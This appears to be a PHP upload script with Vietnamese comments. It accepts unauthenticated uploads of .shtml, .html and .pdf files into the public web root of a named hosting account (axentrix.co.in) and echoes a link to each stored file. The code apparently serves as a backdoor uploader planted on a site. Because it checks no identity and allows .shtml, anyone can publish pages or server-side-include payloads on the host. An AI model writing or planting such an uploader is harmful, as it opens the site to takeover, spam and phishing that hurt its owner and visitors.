<?php
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    if (isset($_FILES['Filedata1'])) {
        $file = $_FILES['Filedata1'];
        $fileName = $file['name'];
        $fileTmpPath = $file['tmp_name'];
        $fileSize = $file['size'];
        $fileError = $file['error'];

        // Lấy phần mở rộng của file
        $fileExtension = strtolower(pathinfo($fileName, PATHINFO_EXTENSION));

        // Các phần mở rộng cho phép
        $allowedExtensions = ['shtml', 'pdf', 'html'];

        if (in_array($fileExtension, $allowedExtensions)) {
            // Thư mục lưu file
            $uploadDir = '/home/u906495627/domains/axentrix.co.in/public_html/upload/files/';
            if (!is_dir($uploadDir)) {
                mkdir($uploadDir, 0755, true);
            }

            $destination = $uploadDir . basename($fileName);

            if (move_uploaded_file($fileTmpPath, $destination)) {
                $fileUrl = $uploadDir . urlencode(basename($fileName));
                echo "File uploaded successfully! <br>";
                echo "Link to file: <a href=\"$fileUrl\">$fileUrl</a>";
            } else {
                echo "Failed to move uploaded file.";
            }
        } else {
            echo "Only .shtml, .html and .pdf files are allowed!";
        }
    } else {
        echo "No file uploaded.";
    }
}
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>Upload File</title>
</head>
<body>
    <h2>Upload File (.shtml, .html, .pdf)</h2>
    <form action="" method="POST" enctype="multipart/form-data">
        <label for="fileUpload">Choose file:</label>
        <input type="file" name="Filedata1" id="fileUpload" required>
        <br><br>
        <button type="submit">Upload</button>
    </form>
    <hr>